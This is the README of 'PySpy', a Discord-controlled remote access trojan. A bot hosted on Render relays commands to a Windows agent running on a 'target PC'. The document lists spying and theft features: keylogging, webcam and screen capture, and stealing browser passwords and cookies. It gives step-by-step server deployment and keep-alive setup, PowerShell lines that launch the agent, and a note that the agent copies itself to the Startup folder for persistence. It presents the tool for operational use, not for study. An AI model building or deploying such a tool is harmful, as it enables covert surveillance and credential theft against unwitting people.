# PySpy Render Host + Windows Agent Relay

24/7 Discord command-and-control where the **bot lives on Render** (free Web Service, kept
awake by UptimeRobot) and a **Windows agent EXE** on the target PC executes the real
Windows commands through a relay.

## How it works

```
Discord  <--->  Render bot (bot.py, always on)
                     ^
                     |  HTTP poll + result post (outbound only, works behind NAT)
                     |
              Windows agent EXE (PySpyAgent.exe)
```

- All commands use the `/` prefix (e.g. `/screenshot`, `/cmd dir`, `/systeminfo`).
- When a Windows agent is connected (polls every few seconds), **every command is forwarded
  to it** and the result is posted back to the Discord session channel — full Windows
  command set, including `!powershell`, `!screenshot`, `!webcam`, `!keylogdump`, browser
  passwords/cookies, `!wallpaper`, `!tts`, `!clipboard`, `!press`, etc.
- When no agent is connected, the Render bot still answers the host commands itself
  (`/help /status /systeminfo /environment /geolocation /listtasks /killtask /cmd /currentdir /
  cd /listdir /listdirraw /download /upload /delete /discord /exit`) — Linux shell on Render.
- The agent is `PySpyAgent.exe` (built from `agent.py`, same command handlers as PySpy,
  now driven by the relay instead of Discord).

## Files

| File | Purpose |
|---|---|
| `bot.py` | Render web service: Discord bot + HTTP health + `/agent/poll` + `/agent/result` relay |
| `agent.py` | Windows agent source (generated from PySpy script.py) |
| `dist/PySpyAgent.exe` | Built Windows agent (set env vars before running) |
| `requirements.txt` | `discord.py`, `requests`, `psutil` |
| `render.yaml` | Render Blueprint config (free plan, env vars) |
| `Dockerfile` | Optional container build (not needed for Python runtime) |

## Deploy on Render (free)

1. Create a GitHub repo and push `bot.py`, `requirements.txt`, `render.yaml`.
2. Render Dashboard -> **New** -> **Web Service** (or **Blueprint**) -> connect the repo.
   - Runtime: Python
   - Build: `pip install -r requirements.txt`
   - Start: `python bot.py`
   - Plan: **Free**
3. Environment variables (Render -> service -> Environment):
   - `DISCORD_BOT_TOKEN` = the bot token
   - `AGENT_KEY` = a random secret string (e.g. `openssl rand -hex 16`) — the agent must use the same value
   - `GUILD_ID` = `1585046915672711260` (already in render.yaml)
   - `SESSION_CHANNEL` = `host-session` (already in render.yaml)
4. Deploy. The bot creates/reuses one `host-session` channel in the server and answers there.
5. UptimeRobot (free): Add New Monitor -> HTTP(s) -> URL = `https://<service>.onrender.com/`
   (or `/status`) -> interval **5 minutes**. This keeps the free Render instance from spinning
   down after 15 min of no traffic.

## Run the Windows agent

On the Windows PC (target or your own), set the relay URL and key then run the EXE:

```powershell
$env:PYSPY_RELAY_URL = "https://<service>.onrender.com"
$env:PYSPY_AGENT_KEY = "<same AGENT_KEY as Render>"
.\PySpyAgent.exe
```

The agent copies itself to the Startup folder (persistence) and begins polling.
Check `/status` in Discord: it shows `Windows agent: connected`.

## Important notes

- **One bot per token.** Do not run the old PySpy EXE (`Rat-Builder_Updated.exe`) at the
  same time as the Render bot — same token, they will fight for the gateway and commands
  may go to the wrong place or hang. When Render is live, stop the local watchdog
  (`keep_bot_alive.ps1`) and remove/disable the Startup entries
  (`Rat-Builder_Updated.exe`, `KeepBotAlive.vbs`).
- Render free tier can restart the service at any time; the bot reconnects and reuses the
  same `host-session` channel.
- Free Render: 512 MB RAM, 750 instance-hours/month (31 days × 24 h, enough for 24/7).
- Commands only work inside the bot's session channel (`host-session`).
